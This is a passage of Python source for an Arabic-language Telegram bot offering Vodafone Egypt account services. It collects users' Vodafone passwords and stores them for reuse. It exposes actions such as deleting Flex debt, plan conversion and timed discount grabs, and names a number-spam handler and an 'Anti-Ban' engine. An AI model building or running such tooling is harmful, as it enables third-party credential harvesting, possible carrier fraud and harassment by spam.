            ui_btn("btn:acc_numbers", "📱 أرقامي المحفوظة", "acc_numbers"),
            ui_btn("btn:acc_login", "➕ إضافة حساب", "acc_login"),
        ],
        [
            ui_btn("btn:acc_sub", "💎 اشتراكي", "acc_sub"),
            ui_btn("btn:acc_trial", "🎁 تجربة مجانية", "acc_trial"),
        ],
        [
            ui_btn("btn:acc_history", "📜 سجل عملياتي", "acc_history"),
            ui_btn("btn:acc_ref", "🎁 دعوة صديق", "acc_ref"),
        ],
        [ui_btn("btn:acc_logout", "🚪 تسجيل خروج", "acc_logout")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


def build_profile_menu() -> InlineKeyboardMarkup:
    """قائمة الملف الشخصي — عرض وتعديل البيانات الرقمية."""
    rows = [
        [
            ui_btn("btn:profile_view", "👁️ عرض الملف", "profile_view"),
            ui_btn("btn:profile_save", "💾 حفظ التغييرات", "profile_save"),
        ],
        [
            ui_btn("btn:profile_name", "✏️ الاسم", "profile_name"),
            ui_btn("btn:profile_email", "📧 الإيميل", "profile_email"),
        ],
        [
            ui_btn("btn:profile_birth", "🎂 تاريخ الميلاد", "profile_birth"),
            ui_btn("btn:profile_gender", "🚻 النوع", "profile_gender"),
        ],
        [ui_btn("btn:profile_avatar", "🖼️ الصورة الرمزية", "profile_avatar")],
        [back_button()],
    ]
    return InlineKeyboardMarkup(build_rows(rows))


SECTION_BUILDERS = {
    "packages": (build_packages_menu, "📦 *الباقات والعروض*\nاختار الخدمة اللي محتاجها 👇"),
    "system": (build_system_menu, "🔄 *تحويل النظام*\nحوّل خطك لنظام 14 قرش أو نظّف مديونية فليكس 👇"),
    "family": (build_family_menu, "👨‍👩‍👧‍👦 *العيلة و VIP*\nإدارة كاملة لعيلة فليكس والدعوات 👇"),
    "internet": (build_internet_menu, "🌐 *باقات الإنترنت*\nكل باقات النت والتقارير 👇"),
    "line": (build_line_menu, "⚙️ *الخط والرصيد*\nكل حاجة عن خطك وفلوسك 👇"),
    "tools": (build_tools_menu, "🛠️ *أدوات إضافية*\nشات، تروكولر، كاش، OTP وأكتر 👇"),
    "account": (build_account_menu, "🔐 *الحساب والاشتراك*\nأرقامك واشتراكك وإعداداتك 👇"),
    "profile": (build_profile_menu, "👤 *الملف الشخصي*\nاعرض وعدّل بياناتك الرقمية من هنا 👇"),
}


async def show_section(update: Update, user_id: int, section: str) -> None:
    builder_info = SECTION_BUILDERS.get(section)
    if not builder_info:
        await show_main_menu(update, user_id)
        return
    builder, text = builder_info
    markup = builder(user_id) if section == "account" else builder()
    await send_message(update, user_id, text, markup)


# ==============================================================================
#  6.6  شاشة تسجيل الدخول
# ==============================================================================
async def show_login_screen(
    update: Update, user_id: int, context: Optional[ContextTypes.DEFAULT_TYPE] = None
) -> None:
    """شاشة اختيار رقم محفوظ أو إدخال رقم جديد."""
    saved_numbers = get_saved_numbers(user_id)
    if saved_numbers:
        rows: List[List[InlineKeyboardButton]] = []
        for num in saved_numbers:
            acc_name = get_saved_account_name(user_id, num)
            label = f"📱 {num}" + (f" ({acc_name})" if acc_name else "")
            if get_valid_token(user_id, num):
                label += " 🔑"
            rows.append([InlineKeyboardButton(label, callback_data=f"use_num:{num}")])
        rows.append([InlineKeyboardButton("📞 إدخال رقم جديد", callback_data="new_login")])
        rows.append([InlineKeyboardButton("🔙 رجوع", callback_data="main_menu")])
        text = (
            "🔐 *تسجيل الدخول*\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "اختار رقم محفوظ (🔑 = جلسة جاهزة) أو ضيف رقم جديد.\n"
            "جلساتك محفوظة 72 ساعة بدون تسجيل خروج 😉"
        )
        await send_message(update, user_id, text, InlineKeyboardMarkup(rows))
    else:
        set_state(user_id, "login_phone")
        await send_message(
            update,
            user_id,
            "🔐 *تسجيل الدخول*\n━━━━━━━━━━━━━━━━━━\n"
            "ابعت رقم فودافون بتاعك (11 رقم).\nمثال: `01012345678`",
            InlineKeyboardMarkup([[cancel_button()]]),
        )


# ==============================================================================
#  6.7  لوحة تحكم الإدارة
# ==============================================================================
def build_admin_panel() -> InlineKeyboardMarkup:
    rows = [
        [
            InlineKeyboardButton("📊 إحصائيات", callback_data="admin_stats"),
            InlineKeyboardButton("👥 المستخدمين", callback_data="admin_users"),
        ],
        [
            InlineKeyboardButton("💎 الاشتراكات", callback_data="admin_subs"),
            InlineKeyboardButton("🎁 التجارب", callback_data="admin_trials"),
        ],
        [
            InlineKeyboardButton("💳 طلبات الدفع", callback_data="admin_payments"),
            InlineKeyboardButton("🧩 مدير الواجهة", callback_data="admin_ui"),
        ],
        [
            InlineKeyboardButton("⚙️ خصومات مثبّتة", callback_data="admin_fixed"),
            InlineKeyboardButton("📢 بث رسالة", callback_data="admin_broadcast"),
        ],
        [
            InlineKeyboardButton("🔔 قنوات الانضمام", callback_data="admin_join"),
            InlineKeyboardButton("🛠️ وضع الصيانة", callback_data="admin_maintenance"),
        ],
        [
            InlineKeyboardButton("🚫 الحظر", callback_data="admin_ban"),
            InlineKeyboardButton("👑 إدارة الأدمن", callback_data="admin_admins"),
        ],
        [
            InlineKeyboardButton("📜 السجل", callback_data="admin_logs"),
            InlineKeyboardButton("⚙️ إعدادات عامة", callback_data="admin_settings"),
        ],
        [InlineKeyboardButton("🗄️ نسخة احتياطية للقاعدة", callback_data="admin_backup")],
        [InlineKeyboardButton(BACK_MAIN, callback_data="main_menu")],
    ]
    return InlineKeyboardMarkup(rows)


async def show_admin_panel(update: Update, user_id: int) -> None:
    if not is_admin(user_id):
        await send_message(update, user_id, "⛔ غير مصرح.")
        return
    stats = get_stats()
    text = (
        "👑 *لوحة تحكم الإدارة — God Mode*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👥 المستخدمين: *{stats['total_users']}*\n"
        f"🔑 جلسات نشطة: *{stats['active_sessions']}*\n"
        f"📱 أرقام محفوظة: *{stats['saved_numbers']}*\n"
        f"💎 اشتراكات نشطة: *{stats['active_subs']}*\n"
        f"🎁 تجارب: *{stats['trials']}*\n"
        f"⏰ خصومات محجوزة: *{stats['pending_discounts']}*\n"
        f"⚙️ خصومات مثبّتة: *{stats['fixed_discounts']}*\n"
        f"💳 طلبات دفع معلّقة: *{stats['pending_payments']}*\n"
        f"🚫 محظورين: *{stats['banned']}*\n"
        f"🎁 إحالات: *{stats['referrals']}*\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "اختار القسم 👇"
    )
    await send_message(update, user_id, text, build_admin_panel())


# ==============================================================================
#  القسم 7 (أ) : معالجات المستخدم — الأساسيات والباقات والنظام
# ==============================================================================

# حالة محادثة الشات المباشر لكل مستخدم
CHAT_SESSIONS: Dict[int, Dict[str, Any]] = {}


# ==============================================================================
#  7.1  فحص الوصول (حظر / صيانة / انضمام / اشتراك)
# ==============================================================================
async def check_user_access(update: Update, user_id: int, is_callback: bool = False) -> bool:
    """يتحقق من كل قيود الوصول قبل تنفيذ أي أمر."""
    if is_user_banned(user_id) and not is_admin(user_id):
        if is_callback:
            await answer_callback(update, "⛔ أنت محظور.", alert=True)
        else:
            await send_message(update, user_id, TXT_BANNED)
        return False

    if get_setting("maintenance_mode", "0") == "1" and not is_admin(user_id):
        msg = get_setting("maintenance_message", TXT_MAINTENANCE)
        if is_callback:
            await answer_callback(update, "🛠️ صيانة", alert=True)
        await send_message(update, user_id, msg)
        return False

    # قنوات الانضمام الإجباري
    if get_setting("force_join_enabled", "0") == "1" and not is_admin(user_id):
        channels = get_json_setting("force_join_channels", [])
        missing = []
        for ch in channels:
            try:
                member = await update.get_bot().get_chat_member(chat_id=ch, user_id=user_id)
                if member.status in ("left", "kicked"):
                    missing.append(ch)
            except Exception:
                # لو البوت مش أدمن في القناة، منعطّلش المستخدم
                continue
        if missing:
            rows = [
                [InlineKeyboardButton(f"🔔 انضم: {ch}", url=f"https://t.me/{str(ch).lstrip('@')}")]
                for ch in missing
            ]
            rows.append([InlineKeyboardButton("✅ تحققت من الانضمام", callback_data="check_join")])
            if is_callback:
                await answer_callback(update, "لازم تنضم للقنوات الأول.", alert=True)
            await send_message(update, user_id, TXT_FORCE_JOIN, InlineKeyboardMarkup(rows))
            return False

    # الاشتراك
    if (
        not is_admin(user_id)
        and not is_free_mode()
        and not is_subscription_active(user_id)
    ):
        contact = get_setting("support_contact", "@Q9_TV")
        if is_callback:
            await answer_callback(update, "🔒 محتاج اشتراك.", alert=True)
        await send_message(
            update,
            user_id,
            f"{TXT_SUBSCRIPTION_REQUIRED}\n\n📞 التواصل: {contact}",
            InlineKeyboardMarkup(
                [
                    [InlineKeyboardButton("💎 الاشتراك", callback_data="acc_sub")],
                    [InlineKeyboardButton("🎁 تجربة مجانية", callback_data="acc_trial")],
                ]
            ),
        )
        return False

    return True


# ==============================================================================
#  7.2  مساعد كلمة المرور
# ==============================================================================
PASSWORD_ACTIONS = {
    "flex260": "تفعيل فليكس 260 بـ 20",
    "note15": "تفعيل نوت فليكس 15",
    "riha": "تفعيل ريح بالك",
    "fixed_add": "إضافة خصم مثبّت",
    "discount": "تنفيذ خصم فليكس",
    "ora": "تفعيل 6 هدايا فودافون",
    "sys_convert": "تحويل النظام لـ 14 قرش",
}


async def ensure_password(
    update: Update,
    user_id: int,
    phone: str,
    action: str,
    payload: Optional[Dict[str, Any]] = None,
) -> Optional[str]:
    """يرجّع كلمة المرور من الكاش أو يطلبها من المستخدم."""
    pw = get_saved_password(user_id, phone)
    if pw:
        return pw
    set_state(user_id, "ask_password", phone=phone, action=action, payload=payload or {})
    label = PASSWORD_ACTIONS.get(action, "العملية")
    await send_message(
        update,
        user_id,
        f"🔑 *كلمة مرور فودافون مطلوبة*\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"عشان ننفّذ: *{label}*\n"
        f"📱 الرقم: `{phone}`\n\n"
        f"ابعت كلمة المرور (هنشفرها ونحفظها 72 ساعة).",
        InlineKeyboardMarkup([[cancel_button()]]),
    )
    return None


async def run_password_action(
    update: Update, user_id: int, phone: str, action: str, password: str, payload: Dict[str, Any]
) -> None:
    """تنفيذ العملية المعلّقة بعد استلام كلمة المرور."""
    if action == "flex260":
        await action_flex260(update, user_id, phone, password)
    elif action == "note15":
        await action_note15(update, user_id, phone, password)
    elif action == "riha":
        await action_riha(update, user_id, phone, password)
    elif action == "fixed_add":
        await action_fixed_add(update, user_id, phone, password)
    elif action == "discount":
        await action_flex_discount(update, user_id, phone, password, payload.get("offers"))
    elif action == "ora":
        await action_ora_exec(update, user_id, phone, password)
    elif action == "sys_convert":
        await action_system_convert(update, user_id, bool(payload.get("slow")))
    else:
        await show_main_menu(update, user_id)


# ==============================================================================
#  7.2.1  تحويل النظام (14 قرش / حذف مديونية)
# ==============================================================================
@single_flight("sys_convert")
async def action_system_convert(update: Update, user_id: int, slow: bool = False) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    password = await ensure_password(update, user_id, user["phone"], "sys_convert", {"slow": bool(slow)})
    if not password:
        return
    await typing(update)
    label = "slowAES" if slow else "عادي"
    await send_message(update, user_id, f"⏳ جاري التحويل لنظام 14 قرش ({label})...")
    try:
        result = await convert_to_14_qirsh(user["phone"], password)
    except Exception as exc:  # noqa: BLE001
        result = f"❌ تعذر التحويل: {exc}"
    await send_message(
        update, user_id, result,
        InlineKeyboardMarkup([[back_button("sec_system")], [back_button()]]),
    )


@single_flight("del_debt")
async def action_delete_debt(update: Update, user_id: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    await typing(update)
    try:
        result = await delete_flex_debt(user["access_token"], user["phone"])
        msg = result.get("message", "") if isinstance(result, dict) else str(result)
    except Exception as exc:  # noqa: BLE001
        msg = f"❌ تعذر حذف المديونية: {exc}"
    await send_message(
        update, user_id, msg or "ℹ️ مفيش نتيجة.",
        InlineKeyboardMarkup([[back_button("sec_system")], [back_button()]]),
    )


# ==============================================================================
#  7.3  /start و /admin و /help
# ==============================================================================
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    if not user:
        return
    user_id = user.id

    if not await check_user_access(update, user_id):
        return

    record_user_activity(user_id)
    log_activity(user_id, "start", user.full_name or "")

    # التقاط رابط الدعوة: https://t.me/<bot>?start=ref_<id>
    if context.args:
        arg = str(context.args[0]).strip()
        if arg.startswith("ref_"):
            try:
                referrer_id = int(re.sub(r"\D", "", arg[4:]) or "0")
            except Exception:
                referrer_id = 0
            if referrer_id and referrer_id != user_id:
                if save_referral(user_id, referrer_id):
                    log_activity(user_id, "referral_join", str(referrer_id))

    # رسالة الترحيب لأول مرة
    if not get_user(user_id) and not get_saved_numbers(user_id):
        welcome = (
            "⚡ *أهلاً بيك في ULTIMATE VODAFONE BOT* ⚡\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━\n"
            "أقوى بوت خدمات فودافون في مصر 🇪🇬\n\n"
            "✅ باقات وعروض وخصومات\n"
            "✅ تحويل نظام 14 قرش\n"
            "✅ عيلة فليكس و VIP\n"
            "✅ باقات إنترنت\n"
            "✅ تحويل رصيد وشحن كروت\n"
            "✅ أدوات ذكية (تروكولر / كاش / OTP)\n\n"
            "🔐 *سجّل دخولك مرة واحدة* والبوت هيفضل فاتح معاك 72 ساعة بدون خروج.\n"
            "🛡️ محرك Anti-Ban شغّال عشان خطك يفضل آمن.\n"
        )
        await send_message(update, user_id, welcome)
        await show_login_screen(update, user_id, context)
        return

    await show_main_menu(update, user_id)


async def cmd_admin(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not update.effective_user:
        return
    await show_admin_panel(update, update.effective_user.id)


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    text = (
        "ℹ️ *مساعدة البوت*\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "🔹 /start — القائمة الرئيسية\n"
        "🔹 /admin — لوحة الإدارة (للأدمن)\n"
        "🔹 /id — يعرض الـ ID بتاعك\n"
        "🔹 /profile — ملفك الشخصي\n"
        "🔹 /balance — تفاصيل الرصيد\n"
        "🔹 /points — نقاط فودافون\n"
        "🔹 /cancel — إلغاء أي عملية\n\n"
        "كل الأزرار بتشتغل بشاشة واحدة، ولو حصل خطأ جرّب /start."
    )
    await send_message(update, update.effective_user.id, text)


async def cmd_id(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user = update.effective_user
    await send_message(
        update, user.id, f"🆔 ID بتاعك: `{user.id}`\n👤 الاسم: {user.full_name}"
    )


async def cmd_cancel(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user_id = update.effective_user.id
    clear_state(user_id)
    CHAT_SESSIONS.pop(user_id, None)
    await send_message(update, user_id, "✅ تم إلغاء العملية.", build_main_menu(user_id))


async def cmd_profile(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user_id = update.effective_user.id
    if not await check_user_access(update, user_id):
        return
    await action_profile_view(update, user_id)


async def cmd_balance(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user_id = update.effective_user.id
    if not await check_user_access(update, user_id):
        return
    await action_line_balance(update, user_id)


async def cmd_points(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    user_id = update.effective_user.id
    if not await check_user_access(update, user_id):
        return
    await action_line_loyalty(update, user_id)


# ==============================================================================
#  7.4  راوتر الرسائل النصية
# ==============================================================================
async def on_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    message = update.message
    user = update.effective_user
    if not message or not user or not message.text:
        return
    user_id = user.id

    if not await check_user_access(update, user_id):
        return

    # تجديد صامت للتوكن لو قرب يخلص (Zero-Logout)
    if get_user(user_id):
        await ensure_fresh_token(user_id)

    text = message.text.strip()
    state = get_state(user_id)
    data = get_state_data(user_id)

    # الشات المباشر: أي رسالة تتبعت لخدمة العملاء
    if user_id in CHAT_SESSIONS and not text.startswith("/"):
        await safe_delete_message(message)
        await handle_chat_message(update, user_id, text)
        return

    # نحذف رسالة المستخدم للحفاظ على الشاشة نظيفة
    await safe_delete_message(message)

    try:
        if state == "login_phone":
            await handle_login_phone(update, user_id, text)
        elif state == "login_password":
            await handle_login_password(update, user_id, text, data)
        elif state == "ask_password":
            await handle_password_input(update, user_id, text, data)
        elif state == "fam_invite_phone":
            await handle_fam_invite_phone(update, user_id, text)
        elif state == "fam_invite_pct":
            await handle_fam_invite_pct(update, user_id, text, data)
        elif state == "fam_flying_phone":
            await handle_fam_flying_phone(update, user_id, text)
        elif state == "fam_flying_pct":
            await handle_fam_flying_pct(update, user_id, text, data)
        elif state == "fam_flying_count":
            await handle_fam_flying_count(update, user_id, text, data)
        elif state == "fam_accept_owner":
            await handle_fam_accept(update, user_id, text)
        elif state == "fam_cancel_phone":
            await handle_fam_cancel(update, user_id, text)
        elif state == "fam_remove_phone":
            await handle_fam_remove(update, user_id, text)
        elif state == "fam_quota_phone":
            await handle_fam_quota_phone(update, user_id, text)
        elif state == "fam_quota_pct":
            await handle_fam_quota_pct(update, user_id, text, data)
        elif state == "transfer_receiver":
            await handle_transfer_receiver(update, user_id, text)
        elif state == "transfer_amount":
            await handle_transfer_amount(update, user_id, text, data)
        elif state == "transfer_otp":
            await handle_transfer_otp(update, user_id, text, data)
        elif state == "flextransfer_receiver":
            await handle_flextransfer_receiver(update, user_id, text)
        elif state == "flextransfer_amount":
            await handle_flextransfer_amount(update, user_id, text, data)
        elif state == "recharge_card":
            await handle_recharge_card(update, user_id, text)
        elif state == "dsl_discount_landline":
            await handle_dsl_discount_landline(update, user_id, text)
        elif state == "recharge_target":
            await handle_recharge_target(update, user_id, text, data)
        elif state == "pass_current":
            await handle_pass_current(update, user_id, text)
        elif state == "pass_new":
            await handle_pass_new(update, user_id, text, data)
        elif state == "stop_nid":
            await handle_stop_nid(update, user_id, text)
        elif state == "truecaller_number":
            await handle_truecaller(update, user_id, text)
        elif state == "wallet_number":
            await handle_wallet(update, user_id, text)
        elif state == "spam_number":
            await handle_spam_number(update, user_id, text)
        elif state == "spam_count":
            await handle_spam_count(update, user_id, text, data)
        elif state == "profile_name":
            await handle_profile_name(update, user_id, text)
        elif state == "profile_email":
            await handle_profile_email(update, user_id, text)
        elif state == "profile_birth":
            await handle_profile_birth(update, user_id, text)
        elif state == "admin_broadcast_text":
            await handle_admin_broadcast(update, user_id, text)
        elif state == "admin_add_admin":
            await handle_admin_add_admin(update, user_id, text)
        elif state == "admin_add_fixed":
            await handle_admin_add_fixed(update, user_id, text)
        elif state == "admin_maintenance_msg":
            await handle_admin_maintenance_msg(update, user_id, text)
        elif state == "admin_add_channel":
            await handle_admin_add_channel(update, user_id, text)
        elif state == "admin_ban_id":
            await handle_admin_ban_id(update, user_id, text)
        elif state == "admin_unban_id":
            await handle_admin_unban_id(update, user_id, text)
        elif state == "admin_add_sub":
            await handle_admin_add_sub(update, user_id, text)
        elif state == "admin_ui_label":
            await handle_admin_ui_label(update, user_id, text, data)
        elif state == "admin_pay_amount":
            await handle_admin_pay_amount(update, user_id, text)
        elif state == "pay_amount":
            await handle_user_pay_amount(update, user_id, text)
        elif state == "pay_sender":
            await handle_user_pay_sender(update, user_id, text, data)
        else:
            # رسالة عادية بدون حالة: لو المستخدم بعت رقم موبايل مباشرة نبدأ تسجيل الدخول على طول
            ok_phone, phone_norm = validate_phone(text)
            if ok_phone:
                set_state(user_id, "login_password", phone=phone_norm)
                prefix = "➕ *إضافة حساب جديد*" if get_user(user_id) else "🔐 *تسجيل الدخول*"
                await send_message(
                    update, user_id,
                    f"{prefix}\n━━━━━━━━━━━━━━━━━━\n"
                    f"📱 الرقم: `{phone_norm}`\n🔑 ابعت كلمة مرور فودافون بتاعتك:",
                    InlineKeyboardMarkup([[cancel_button()]]),
                )
            else:
                await send_message(
                    update,
                    user_id,
                    "🤔 مش فاهم الرسالة دي.\nاستخدم القائمة أو /start",
                    build_main_menu(user_id),
                )
    except Exception as exc:  # noqa: BLE001
        logger.exception(f"on_text error: {exc}")
        clear_state(user_id)
        await send_message(
            update,
            user_id,
            f"❌ حصل خطأ غير متوقع.\n`{str(exc)[:150]}`",
            build_main_menu(user_id),
        )


# ==============================================================================
#  7.5  تسجيل الدخول
# ==============================================================================
async def handle_login_phone(update: Update, user_id: int, text: str) -> None:
    ok, phone_or_err = validate_phone(text)
    if not ok:
        await send_message(
            update, user_id, phone_or_err + "\nابعت الرقم تاني 👇",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    phone = phone_or_err
    set_state(user_id, "login_password", phone=phone)
    await send_message(
        update,
        user_id,
        f"📱 الرقم: `{phone}`\n🔑 ابعت كلمة مرور فودافون بتاعتك:",
        InlineKeyboardMarkup([[cancel_button()]]),
    )


async def handle_login_password(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    phone = data.get("phone")
    if not phone:
        clear_state(user_id)
        await show_login_screen(update, user_id)
        return

    ok, normalized = validate_phone(phone)
    if ok:
        phone = normalized
    password = text.strip()
    if not password:
        await send_message(
            update, user_id, "🔑 ابعت كلمة المرور الأول:",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return
    await typing(update)
    logger.info("[LOGIN] attempt phone=%s", mask_phone(phone))
    try:
        session = await login_vodafone_full(phone, password, "main")
    except Exception as exc:  # noqa: BLE001
        logger.warning(
            "[LOGIN] failed phone=%s error=%s",
            mask_phone(phone),
            str(exc)[:200],
        )
        # الحالة بتفضل login_password عشان المستخدم يقدر يبعت الباسورد تاني على طول
        set_state(user_id, "login_password", phone=phone)
        await send_message(
            update,
            user_id,
            f"{exc}\n\nجرّب تاني أو اضغط إلغاء.",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return

    token, expiry = session["access_token"], session["expiry"]
    logger.info(
        "[LOGIN] success phone=%s expiry=%s",
        mask_phone(phone),
        expiry.strftime("%Y-%m-%d %H:%M:%S"),
    )

    clear_state(user_id)
    # مهم: نحفظ الجلسة فوراً قبل أي طلب إضافي للاسم/الداشبورد — عشان فشل الشبكة بعد كده مايضيّعش الدخول
    fallback_name = ""
    try:
        fallback_name = update.effective_user.first_name or "صديقي"
    except Exception:
        fallback_name = "صديقي"
    save_user(
        user_id, phone, token, expiry, extract_name_from_jwt(token, fallback_name),
        refresh_token=session.get("refresh_token", ""), source=session.get("source", "mobile"),
    )
    save_password(user_id, phone, password)
    reset_user_context(user_id)
    try:
        account_name = await asyncio.wait_for(
            fetch_vodafone_customer_name(token, phone, fallback_name), timeout=8
        )
    except Exception:
        account_name = extract_name_from_jwt(token, fallback_name)
    if account_name and account_name != "صديقي":
        try:
            save_user(
                user_id, phone, token, expiry, account_name,
                refresh_token=session.get("refresh_token", ""), source=session.get("source", "mobile"),
            )
        except Exception:
            pass
    log_activity(user_id, "login", mask_phone(phone))

    # مكافأة الإحالة عند أول تسجيل دخول ناجح
    reward_note = ""
    referrer_id = get_pending_referral(user_id)
    if referrer_id:
        mark_referral_rewarded(user_id)
        try:
            add_subscription(referrer_id, days=REFERRAL_REWARD_DAYS, plan="trial")
            log_activity(referrer_id, "referral_reward", str(user_id))
            await update.get_bot().send_message(
                chat_id=referrer_id,
                text=(
                    "🎉 *مكافأة دعوة!*\n"
                    f"صديقك سجّل دخول، وخدت *{REFERRAL_REWARD_DAYS} أيام* اشتراك مجاني 💎"
                ),
                parse_mode=ParseMode.MARKDOWN,
            )
        except Exception:
            pass
        reward_note = "\n🎁 تم احتساب دعوتك — صاحب الدعوة استلم مكافأته."

    await send_message(
        update,
        user_id,
        f"✅ *تم تسجيل الدخول بنجاح*\n"
        f"👤 أهلاً {account_name}!\n"
        f"📱 {phone}\n"
        f"🔐 جلسة محفوظة 72 ساعة — مش هتحتاج تسجل دخول تاني.{reward_note}",
    )
    await show_main_menu(update, user_id, force=True)


async def handle_password_input(update: Update, user_id: int, text: str, data: Dict[str, Any]) -> None:
    phone = data.get("phone")
    action = data.get("action")
    payload = data.get("payload") or {}
    password = text.strip()

    if not phone or not action:
        clear_state(user_id)
        await show_main_menu(update, user_id)
        return
    ok, normalized = validate_phone(phone)
    if ok:
        phone = normalized
    if not password:
        await send_message(update, user_id, "🔑 ابعت كلمة المرور:", InlineKeyboardMarkup([[cancel_button()]]))
        return

    # نتأكد من كلمة المرور الأول قبل ما نستبدل المحفوظة (عشان الباسورد الغلط ما يضيّعش الجلسة)
    await typing(update)
    try:
        session = await login_vodafone_full(phone, password, "main")
    except Exception as exc:  # noqa: BLE001
        set_state(user_id, "ask_password", phone=phone, action=action, payload=payload)
        await send_message(
            update, user_id,
            f"{exc}\n\n🔑 ابعت كلمة المرور الصحيحة تاني:",
            InlineKeyboardMarkup([[cancel_button()]]),
        )
        return

    clear_state(user_id)
    save_password(user_id, phone, password)
    # نحدّث جلسة الرقم لو هو الحساب النشط
    save_token(
        user_id, phone, session["access_token"], session["expiry"],
        refresh_token=session.get("refresh_token", ""), source=session.get("source", "mobile"),
    )
    if _active_number(user_id) == phone:
        save_user(
            user_id, phone, session["access_token"], session["expiry"],
            refresh_token=session.get("refresh_token", ""), source=session.get("source", "mobile"),
        )
    await run_password_action(update, user_id, phone, action, password, payload)


# ==============================================================================
#  7.5.1  شاشة تأكيد قبل أي عملية بتخصم فلوس
# ==============================================================================
async def show_confirm(
    update: Update,
    user_id: int,
    title: str,
    details: str,
    ok_callback: str,
    back_callback: str = "main_menu",
) -> None:
    """شاشة تأكيد موحّدة لكل العمليات النهائية اللي بتخصم من الرصيد."""
    text = (
        f"⚠️ *تأكيد: {title}*\n"
        "━━━━━━━━━━━━━━━━━━\n"
        f"{details}\n"
        "━━━━━━━━━━━━━━━━━━\n"
        "❗ العملية نهائية ومش ممكن التراجع عنها بعد التنفيذ."
    )
    await send_message(
        update,
        user_id,
        text,
        InlineKeyboardMarkup(
            [
                [InlineKeyboardButton("✅ تأكيد التنفيذ", callback_data=ok_callback)],
                [InlineKeyboardButton("🔙 رجوع", callback_data=back_callback)],
                [cancel_button()],
            ]
        ),
    )


# ==============================================================================
#  7.6  الباقات — فليكس 2021 / 2024
# ==============================================================================
def build_flex_prices_menu(system: str) -> InlineKeyboardMarkup:
    prices = FLEX_2021_PRICES if system == "2021" else FLEX_2024_PRICES
    rows = []
    row: List[InlineKeyboardButton] = []
    for price in prices:
        row.append(InlineKeyboardButton(f"💎 {price} جنيه", callback_data=f"flex_buy:{system}:{price}"))
        if len(row) == 2:
            rows.append(row)
            row = []
    if row:
        rows.append(row)
    rows.append([back_button("sec_packages")])
    return InlineKeyboardMarkup(rows)


@single_flight("flex_buy")
async def action_flex_buy(update: Update, user_id: int, system: str, price: int) -> None:
    user = get_user(user_id)
    if not user:
        await show_login_screen(update, user_id)
        return
    bundle_id = get_flex_bundle_id(price, system)
    if not bundle_id:
        await send_message(update, user_id, "❌ الباقة غير متاحة.")
        return

    await typing(update)
    await send_message(update, user_id, f"⏳ جاري تفعيل باقة *{price} جنيه*...")
    success, msg = await activate_flex_bundle(user["phone"], user["access_token"], bundle_id)
    log_activity(user_id, "flex_buy", f"{price} => {success}")
    ctx_pop(user_id, "dash")
    await send_message(
        update,
        user_id,
        f"{'✅' if success else '❌'} *نتيجة التفعيل*\n━━━━━━━━━━━━━━━━━━\n{msg}",
        InlineKeyboardMarkup(
            [[InlineKeyboardButton("📦 الباقات", callback_data="sec_packages")], [back_button()]]
        ),
    )


# ==============================================================================
#  7.7  خصم فليكس
# ==============================================================================
@single_flight("flex_discount")
async def action_flex_discount(
    update: Update,
    user_id: int,
    phone: str,
    password: str,
    offers: Optional[List[Dict[str, Any]]] = None,
) -> None:
    await typing(update)
    if not offers:
        await send_message(update, user_id, "⏳ جاري جلب عروض الخصم المتاحة...")
        login_data = await login_for_flex_discount(phone, password)
        if not login_data:
            await send_message(
                update, user_id, "❌ فشل تسجيل الدخول. تأكد من كلمة المرور.",
                InlineKeyboardMarkup([[back_button("sec_packages")]]),
            )
            return
        offers = await get_flex_discount_offers(login_data)
        ctx_set(user_id, "discount_login", login_data)

    if not offers:
        await send_message(
            update,
            user_id,
            "ℹ️ مفيش عروض خصم متاحة لخطك حالياً.\nجرّب تاني بعد شوية.",
            InlineKeyboardMarkup([[back_button("sec_packages")]]),
        )
        return

    ctx_set(user_id, "discount_offers", offers)
    rows = []
    for idx, offer in enumerate(offers[:10]):
        label = f"🎁 {offer.get('name','عرض')[:28]}"
        if offer.get("price"):
            label += f" — {offer['price']}"
        rows.append([InlineKeyboardButton(label, callback_data=f"disc_offer:{idx}")])
    rows.append([back_button("sec_packages")])
    await send_message(
        update,
        user_id,
        f"⚡ *عروض خصم فليكس المتاحة* ({len(offers)})\n"
        f"━━━━━━━━━━━━━━━━━━\nاختار العرض اللي عايزه 👇",
        InlineKeyboardMarkup(rows),
    )


async def action_discount_book(update: Update, user_id: int, phone: str) -> None:
    """حجز الخصم لتنفيذه الساعة 12:01."""
    offers = ctx_get(user_id, "discount_offers")
    if not offers:
        password = get_saved_password(user_id, phone)
        if not password:
            await ensure_password(update, user_id, phone, "discount", {})
            return
        login_data = await login_for_flex_discount(phone, password)
        if not login_data:
            await send_message(update, user_id, "❌ فشل الدخول.")
            return
        offers = await get_flex_discount_offers(login_data)
        ctx_set(user_id, "discount_offers", offers)

    if not offers:
        await send_message(update, user_id, "ℹ️ مفيش عروض متاحة للحجز.")
        return

    rows = []
    for idx, offer in enumerate(offers[:10]):
        label = f"⏰ {offer.get('name','عرض')[:28]}"
        if offer.get("price"):
            label += f" — {offer['price']}"
        rows.append([InlineKeyboardButton(label, callback_data=f"disc_book:{idx}")])
    rows.append([back_button("sec_packages")])
    await send_message(
        update,
        user_id,
        "⏰ *حجز خصم فليكس*\n━━━━━━━━━━━━━━━━━━\n"
        "اختار العرض، وهيتنفذ تلقائياً الساعة *12:01* بتوقيت القاهرة.",
